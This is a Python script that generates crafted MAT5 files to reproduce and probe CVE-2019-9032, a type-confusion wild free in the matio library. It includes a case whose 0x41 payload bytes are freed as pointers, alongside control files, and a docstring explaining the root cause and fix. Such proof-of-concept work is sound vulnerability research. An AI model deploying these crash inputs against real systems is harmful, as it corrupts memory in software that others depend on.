#!/usr/bin/env python3
"""Generate MAT5 files that probe the complex-char type-confusion free of
matio.cve-2019-9032.

The reported crash is a wild free in Mat_VarFree (src/mat.c): a variable with
the complex flag set (MAT_F_COMPLEX) whose class is MAT_C_CHAR is read in
Read5 (src/mat5.c) into a plain data buffer (calloc(nbytes+1,1)), with
isComplex left set; at cleanup Mat_VarFree casts that plain buffer to a
mat_complex_split_t and frees complex_data->Re and complex_data->Im, which are
the first 16 payload bytes reinterpreted as pointers.

Invariant: when matvar->isComplex is true, matvar->data and
matvar->internal->data must be NULL or point to a mat_complex_split_t.  The
base char reader in Read5 violates it; the developer fix a0539135 inserts
`if ( matvar->isComplex ) break;` before the char calloc in Read5.

Read5's char branch runs (populating internal->data) only when the complex
char is a cell element or a struct field read through the memory-optimization
path of ReadNextCell / ReadNextStructField; a top-level complex char is read
info-only by matdump, so its plain buffer is never created and it does not
crash under matdump (the top-level path is reachable only through the library
API, recorded as known from source only).

The crash additionally needs the payload's first 16 bytes to form non-NULL
pointers; a NULL payload leaves the type confusion present but free(NULL) is
safe.

Usage: charcplx_make_cases.py OUTDIR HEADER128
HEADER128 is a valid 128-byte MAT5 header (copied from the PoC).
Not a driver against the library API: these are input files for matdump.
"""
import os, sys, struct, zlib

MAT_T_INT8 = 1; MAT_T_UINT16 = 4; MAT_T_INT32 = 5; MAT_T_UINT32 = 6
MAT_T_DOUBLE = 9; MAT_T_UTF16 = 17; MAT_T_MATRIX = 14; MAT_T_COMPRESSED = 15
MAT_C_CELL = 1; MAT_C_DOUBLE = 6; MAT_C_CHAR = 4
MAT_F_COMPLEX = 0x0800

BADPTR = b'\x41' * 16    # Re, Im become 0x4141414141414141 -> wild free
NULLPTR = b'\x00' * 16   # Re, Im become NULL -> free(NULL), no crash


def u32(x):
    return struct.pack('<I', x & 0xffffffff)


def sub(typ, data):
    pad = (-len(data)) % 8
    return u32(typ) + u32(len(data)) + data + b'\x00' * pad


def matrix(cls, flags, dims, name, body_tail):
    af = sub(MAT_T_UINT32, u32(cls | flags) + u32(0))
    dim_sub = sub(MAT_T_INT32, b''.join(u32(d) for d in dims))
    name_sub = sub(MAT_T_INT8, name)
    body = af + dim_sub + name_sub + body_tail
    return u32(MAT_T_MATRIX) + u32(len(body)) + body


def char_elem(complex_, payload, name=b'e'):
    flags = MAT_F_COMPLEX if complex_ else 0
    n = max(1, len(payload) // 2)
    return matrix(MAT_C_CHAR, flags, (1, n), name, sub(MAT_T_UTF16, payload))


def double_elem(complex_, n=4, name=b'e'):
    flags = MAT_F_COMPLEX if complex_ else 0
    blk = sub(MAT_T_DOUBLE, struct.pack('<%dd' % n, *([1.0] * n)))
    tail = blk + (blk if complex_ else b'')
    return matrix(MAT_C_DOUBLE, flags, (1, n), name, tail)


def cell_with(elem, name=b'c'):
    return matrix(MAT_C_CELL, 0, (1, 1), name, elem)


def wrap_z(header, body):
    return header + u32(MAT_T_COMPRESSED) + u32(len(zlib.compress(body, 6))) + zlib.compress(body, 6)


def main():
    outdir, hdrfile = sys.argv[1], sys.argv[2]
    header = open(hdrfile, 'rb').read()[:128]
    assert len(header) == 128
    os.makedirs(outdir, exist_ok=True)
    cases = {
        # complex char via a cell element (Read5 memory-opt path): type confusion
        "cc_cell_bad":  wrap_z(header, cell_with(char_elem(True, BADPTR))),   # crash on base
        "cc_cell_null": wrap_z(header, cell_with(char_elem(True, NULLPTR))),  # type confusion, free(NULL) safe
        # top-level complex char: matdump reads info only, no plain buffer, no crash
        "cc_top_bad":   wrap_z(header, char_elem(True, BADPTR, name=b'x')),
        # controls: no type confusion, safe on every build
        "ctl_cell_char":     wrap_z(header, cell_with(char_elem(False, BADPTR))),
        "ctl_cell_dbl_cplx": wrap_z(header, cell_with(double_elem(True, 4))),
        "ctl_cell_dbl_real": wrap_z(header, cell_with(double_elem(False, 4))),
    }
    for name, data in sorted(cases.items()):
        with open(os.path.join(outdir, name), 'wb') as f:
            f.write(data)
        print("%-20s bytes=%d" % (name, len(data)))


if __name__ == '__main__':
    main()
